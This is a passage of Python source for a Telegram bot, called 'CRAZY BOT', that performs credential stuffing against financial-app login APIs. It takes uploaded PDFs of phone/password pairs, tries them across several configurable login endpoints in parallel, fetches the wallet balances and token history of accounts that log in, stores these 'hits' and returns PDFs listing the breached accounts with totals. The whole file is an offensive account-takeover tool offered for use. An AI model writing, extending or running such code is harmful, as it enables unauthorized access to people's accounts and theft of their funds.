            "🟢 Hits: *" + str(total_all_successes) + "* | 📁 PDFs: *" + str(total_pdfs_sent) + "*\n\n"
            + "\n".join(api_summary_lines)
            + "\n\n▶️ /start"
        )
    else:
        summary = (
            "😔 *No hits!*\n\n"
            "▶️ /start"
        )

    await update.message.reply_text(summary, parse_mode="Markdown")
    await reset_user_session(user_id)

async def reset_user_session(user_id):
    user_data_store.pop(user_id, None)
    user_tasks.pop(user_id, None)
    clear_hits(user_id)

# ==================== API MANAGEMENT HANDLERS ====================
async def add_api_handler(update, context):
    user_id = update.effective_user.id
    if update.callback_query:
        await update.callback_query.answer()
        await update.callback_query.edit_message_text(
            "➕ *Add New API*\n\n"
            "Send format:\n"
            "`API_NAME|LOGIN_URL|WALLET_URL|ORIGIN|REFERER`\n\n"
            "Example:\n"
            "`MyAPI|https://api.myapi.com/app/auth/login|https://api.myapi.com/app/user/account/wallet|https://app-web.myapi.com|https://app-web.myapi.com/login`\n\n"
            "✏️ Send API details:",
            parse_mode="Markdown"
        )
    else:
        await update.message.reply_text(
            "➕ *Add New API*\n\n"
            "Send format:\n"
            "`API_NAME|LOGIN_URL|WALLET_URL|ORIGIN|REFERER`\n\n"
            "Example:\n"
            "`MyAPI|https://api.myapi.com/app/auth/login|https://api.myapi.com/app/user/account/wallet|https://app-web.myapi.com|https://app-web.myapi.com/login`\n\n"
            "✏️ Send API details:",
            parse_mode="Markdown"
        )
    return WAITING_FOR_ADD_API

async def process_add_api(update, context):
    user_id = update.effective_user.id
    text = update.message.text.strip()
    parts = text.split("|")

    if len(parts) < 5:
        await update.message.reply_text(
            "❌ Invalid format! Need: `API_NAME|LOGIN_URL|WALLET_URL|ORIGIN|REFERER`\n\n"
            "Try again or /start",
            parse_mode="Markdown"
        )
        return WAITING_FOR_ADD_API

    api_name = parts[0].strip()
    login_url = parts[1].strip()
    wallet_url = parts[2].strip()
    origin = parts[3].strip()
    referer = parts[4].strip()

    if not login_url.startswith(("http://", "https://")):
        await update.message.reply_text("❌ Invalid login URL! Try again.")
        return WAITING_FOR_ADD_API

    api_key = api_name.lower().replace(" ", "_")

    # Auto-generate token_history_url from login_url
    token_history_url = login_url.replace("/auth/login", "/user/token/history")

    custom_apis = load_custom_apis()
    custom_apis[api_key] = {
        "name": api_name,
        "login_url": login_url,
        "wallet_url": wallet_url,
        "token_history_url": token_history_url,
        "origin": origin,
        "referer": referer,
    }
    save_custom_apis(custom_apis)

    await update.message.reply_text(
        f"✅ *API Added Successfully!*\n\n"
        f"📡 Name: *{api_name}*\n"
        f"🔗 Login: `{login_url}`\n"
        f"📜 Token History: `{token_history_url}`\n\n"
        "▶️ /start to use",
        parse_mode="Markdown"
    )
    return ConversationHandler.END

async def edit_apis_handler(update, context):
    user_id = update.effective_user.id
    all_apis = get_all_apis()

    keyboard = []
    for api_key, api_info in all_apis.items():
        keyboard.append([
            InlineKeyboardButton("📝 " + api_info["name"], callback_data="edit_" + api_key),
            InlineKeyboardButton("🗑️ Remove", callback_data="remove_" + api_key)
        ])

    keyboard.append([InlineKeyboardButton("🔙 Back", callback_data="back_to_start")])

    if update.callback_query:
        await update.callback_query.answer()
        await update.callback_query.edit_message_text(
            "⚙️ *Edit APIs*\n\n"
            "Click on an API to update it, or 🗑️ to remove it.\n\n"
            "👇 Select API:",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode="Markdown"
        )
    else:
        await update.message.reply_text(
            "⚙️ *Edit APIs*\n\n"
            "Click on an API to update it, or 🗑️ to remove it.\n\n"
            "👇 Select API:",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode="Markdown"
        )
    return WAITING_FOR_EDIT_API_SELECT

async def handle_edit_api_callback(update, context):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id
    data = query.data

    if data == "back_to_start":
        await query.edit_message_text("▶️ Use /start to begin")
        return ConversationHandler.END

    if data.startswith("remove_"):
        api_key = data.replace("remove_", "")
        custom_apis = load_custom_apis()

        if api_key in custom_apis:
            api_name = custom_apis[api_key]["name"]
            del custom_apis[api_key]
            save_custom_apis(custom_apis)
            await query.edit_message_text(
                f"🗑️ *API Removed!*\n\n"
                f"📡 {api_name} has been permanently deleted.\n\n"
                "▶️ /start to continue",
                parse_mode="Markdown"
            )
        elif api_key in DEFAULT_APIS:
            await query.edit_message_text(
                "⚠️ *Cannot remove default API!*\n\n"
                "Default APIs are protected.\n"
                "▶️ /start to continue",
                parse_mode="Markdown"
            )
        return ConversationHandler.END

    if data.startswith("edit_"):
        api_key = data.replace("edit_", "")
        all_apis = get_all_apis()

        if api_key not in all_apis:
            await query.edit_message_text("❌ API not found! /start")
            return ConversationHandler.END

        api_info = all_apis[api_key]
        user_data_store[user_id] = {"edit_api_key": api_key}

        # Show current token_history_url too
        th_url = api_info.get("token_history_url", "Auto-generated")

        await query.edit_message_text(
            f"📝 *Update API: {api_info['name']}*\n\n"
            f"Current details:\n"
            f"`{api_info['name']}|{api_info['login_url']}|{api_info['wallet_url']}|{api_info['origin']}|{api_info['referer']}`\n\n"
            f"📜 Token History: `{th_url}`\n\n"
            "Send new details in same format:\n"
            "`API_NAME|LOGIN_URL|WALLET_URL|ORIGIN|REFERER`\n\n"
            "Or send same to keep unchanged.",
            parse_mode="Markdown"
        )
        return WAITING_FOR_EDIT_API_DATA

    return WAITING_FOR_EDIT_API_SELECT

async def process_edit_api(update, context):
    user_id = update.effective_user.id
    text = update.message.text.strip()
    parts = text.split("|")

    if len(parts) < 5:
        await update.message.reply_text(
            "❌ Invalid format! Need: `API_NAME|LOGIN_URL|WALLET_URL|ORIGIN|REFERER`\n\n"
            "Try again:",
            parse_mode="Markdown"
        )
        return WAITING_FOR_EDIT_API_DATA

    api_name = parts[0].strip()
    login_url = parts[1].strip()
    wallet_url = parts[2].strip()
    origin = parts[3].strip()
    referer = parts[4].strip()

    if not login_url.startswith(("http://", "https://")):
        await update.message.reply_text("❌ Invalid login URL! Try again:")
        return WAITING_FOR_EDIT_API_DATA

    edit_data = user_data_store.get(user_id, {})
    old_api_key = edit_data.get("edit_api_key")

    if not old_api_key:
        await update.message.reply_text("❌ Error! /start")
        return ConversationHandler.END

    all_apis = get_all_apis()
    if old_api_key not in all_apis:
        await update.message.reply_text("❌ API not found! /start")
        return ConversationHandler.END

    new_api_key = api_name.lower().replace(" ", "_")

    # Auto-generate token_history_url
    token_history_url = login_url.replace("/auth/login", "/user/token/history")

    custom_apis = load_custom_apis()

    if old_api_key in custom_apis:
        del custom_apis[old_api_key]

    custom_apis[new_api_key] = {
        "name": api_name,
        "login_url": login_url,
        "wallet_url": wallet_url,
        "token_history_url": token_history_url,
        "origin": origin,
        "referer": referer,
    }
    save_custom_apis(custom_apis)

    await update.message.reply_text(
        f"✅ *API Updated!*\n\n"
        f"📡 Name: *{api_name}*\n"
        f"🔗 Login: `{login_url}`\n"
        f"📜 Token History: `{token_history_url}`\n\n"
        "▶️ /start to use",
        parse_mode="Markdown"
    )
    return ConversationHandler.END

# ==================== TELEGRAM HANDLERS ====================
async def start(update, context):
    user = update.effective_user
    user_id = user.id
    existing_task = user_tasks.get(user_id)
    if existing_task and not existing_task.done():
        existing_task.cancel()
    await reset_user_session(user_id)
    save_chat_history(user_id, user.username, user.first_name, user.last_name, "command", "/start")

    keyboard = [
        [InlineKeyboardButton("🚀 ALL APIs (Parallel)", callback_data="api_all")],
        [InlineKeyboardButton("➕ Add API", callback_data="add_api")],
        [InlineKeyboardButton("⚙️ Edit APIs", callback_data="edit_apis")],
    ]

    all_apis = get_all_apis()

    await update.message.reply_text(
        "🤖 *CRAZY BOT*\n"
        f"📡 *{len(all_apis)} APIs* | ⏱️ *{FIXED_DELAY}s delay*\n"
        "💰 *Balance + 📜 Last Date* fetching enabled!\n\n"
        "📄 *Upload PDF* with `phone password`\n"
        "👇 *Choose:*",
        reply_markup=InlineKeyboardMarkup(keyboard),
        parse_mode="Markdown"
    )
    return WAITING_FOR_API_SELECTION

async def handle_api_selection(update, context):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id
    selected = query.data

    if selected == "api_all":
        all_apis = get_all_apis()
        user_data_store[user_id] = {
            "mode": "all",
            "apis": all_apis,
        }
        await query.edit_message_text(
            f"✅ *{len(all_apis)} APIs* | ⏱️ *{FIXED_DELAY}s* delay\n"
            "💰 Balance + 📜 Last Date fetching enabled!\n\n"
            "📄 *Send PDF* (`phone password`)\n"
            "📤 *Upload now:*",
            parse_mode="Markdown"
        )
        return WAITING_FOR_PDF

    elif selected == "add_api":
        return await add_api_handler(update, context)

    elif selected == "edit_apis":
        return await edit_apis_handler(update, context)

    return WAITING_FOR_API_SELECTION

async def handle_pdf(update, context):
    user_id = update.effective_user.id
    user_data = user_data_store.get(user_id, {})

    if not user_data.get("apis"):
        await update.message.reply_text("⚠️ First select mode! /start")
        return ConversationHandler.END

    file = await update.message.document.get_file()
    pdf_bytes = await file.download_as_bytearray()
    file_name = update.message.document.file_name

    print(f"\n📄 PDF received from user {user_id}: {file_name}")

    credentials = extract_credentials_from_pdf(pdf_bytes)
    if not credentials:
        await update.message.reply_text(
            "😔 *No credentials found in PDF!*\n\n"
            "Make sure PDF contains:\n"
            "Phone number (10 digits)\n"
            "Password\n\n"
            "Format: `9876543210 password123`\n\n"
            "▶️ /start to try again",
            parse_mode="Markdown"
        )
        return ConversationHandler.END

    user_data["credentials"] = credentials
    user_data_store[user_id] = user_data

    await update.message.reply_text(
        f"📄 *PDF OK* — {len(credentials)} accounts | {len(user_data['apis'])} APIs\n"
        "🚀 *Starting...*",
        parse_mode="Markdown"
    )

    apis = user_data.get("apis", {})

    await update.message.reply_text(
        f"🚀 *Running* | 📡 {len(apis)} APIs | 🔢 {len(credentials)} accounts\n"
        "🛑 /stop",
        parse_mode="Markdown"
    )

    task = asyncio.create_task(
        run_all_apis_checking(update, context, user_id, credentials, apis)
    )
    user_tasks[user_id] = task
    return ConversationHandler.END

async def stop_command(update, context):
    user_id = update.effective_user.id
    task = user_tasks.get(user_id)
    if task and not task.done():
        task.cancel()
        await update.message.reply_text(
            "🛑 *Stopping...*\n"
            "⏳ Partial PDFs will be sent for APIs that have hits.\n"
            "⏰ This may take a few minutes...",
            parse_mode="Markdown"
        )
    else:
        await update.message.reply_text("⚠️ *No active process*", parse_mode="Markdown")

async def help_command(update, context):
    await update.message.reply_text(
        "🤖 *CRAZY BOT — Help*\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "*Commands:*\n"
        "/start - Start new session\n"
        "/stop - Stop current process\n"
        "/partial - Send partial results (if bot crashed)\n"
        "/help - Show this help\n\n"
        "*Features:*\n"
        "• Check ALL APIs simultaneously\n"
        "• Separate PDF per API with Balance + Last Date\n"
        "• Add/Edit/Remove APIs\n"
        "• Fixed 3s delay between numbers\n"
        "• Auto-save hits to database\n"
        "• Crash recovery with /partial\n\n"
        "*How to use:*\n"
        "1️⃣ Click 🚀 ALL APIs\n"
        "2️⃣ Upload PDF with phone & password\n"
        "3️⃣ Bot auto-starts with 3s delay\n"
        "4️⃣ Get separate PDF per API with balance & last date\n\n"
        "*PDF Format:*\n"
        "Each line: `phone password`\n"
        "Example: `9876543210 mypassword123`",
        parse_mode="Markdown"
    )

async def partial_command(update, context):
    """Send partial results from DB if bot crashed or PDF didn't arrive"""
    user_id = update.effective_user.id
    all_apis = get_all_apis()
    sent_any = False

    await update.message.reply_text("🔍 *Checking for saved hits...*", parse_mode="Markdown")

    for api_key, api_info in all_apis.items():
        hits = get_hits_for_api(user_id, api_key)
        if hits:
            try:
                pdf_bytes, filename = generate_api_pdf(hits, api_info["name"])
                total_balance = sum(float(h.get("balance", 0)) for h in hits)
                await update.message.reply_document(
                    document=io.BytesIO(pdf_bytes),
                    filename=filename,
                    caption="📁 *" + api_info["name"] + "* — " + str(len(hits)) + " accounts (Recovered)\n💰 Total Balance: *" + "{:.2f}".format(total_balance) + "*"
                )
                sent_any = True
            except Exception as e:
                print(f"Partial PDF error for {api_info['name']}: {e}")

    if not sent_any:
        await update.message.reply_text("😔 *No saved hits found.* Try /start again.", parse_mode="Markdown")
    else:
        await update.message.reply_text("✅ *All recovered PDFs sent!*", parse_mode="Markdown")

# ==================== ERROR HANDLER ====================
async def error_handler(update, context):
    print(f"Update {update} caused error {context.error}")
    traceback.print_exc()

# ==================== MAIN FUNCTION ====================
def main():
    print("="*60)
    print("  🤪 CRAZY BOT STARTING...")
    print("  💰 TOKEN BALANCE + 📜 LAST DATE FETCHING ENABLED!")
    print("="*60)

    init_database()

    custom_count = len(load_custom_apis())
    print(f"  Custom APIs loaded: {custom_count}")
    print(f"  Total APIs: {len(get_all_apis())}")
    print(f"  Fixed delay: {FIXED_DELAY}s")
    print("="*60)

    application = Application.builder().token(BOT_TOKEN).build()

    conv_handler = ConversationHandler(
        entry_points=[CommandHandler("start", start)],
        states={
            WAITING_FOR_API_SELECTION: [CallbackQueryHandler(handle_api_selection)],
            WAITING_FOR_PDF: [MessageHandler(filters.Document.PDF, handle_pdf)],
            WAITING_FOR_ADD_API: [MessageHandler(filters.TEXT & ~filters.COMMAND, process_add_api)],
            WAITING_FOR_EDIT_API_SELECT: [CallbackQueryHandler(handle_edit_api_callback)],
            WAITING_FOR_EDIT_API_DATA: [MessageHandler(filters.TEXT & ~filters.COMMAND, process_edit_api)],
        },
        fallbacks=[
            CommandHandler("start", start),
            CommandHandler("stop", stop_command),
        ],
    )

    application.add_handler(conv_handler)
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("stop", stop_command))
    application.add_handler(CommandHandler("partial", partial_command))
    application.add_error_handler(error_handler)

    print("✅ Bot is running! Press Ctrl+C to stop.")
    print("="*60)

    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
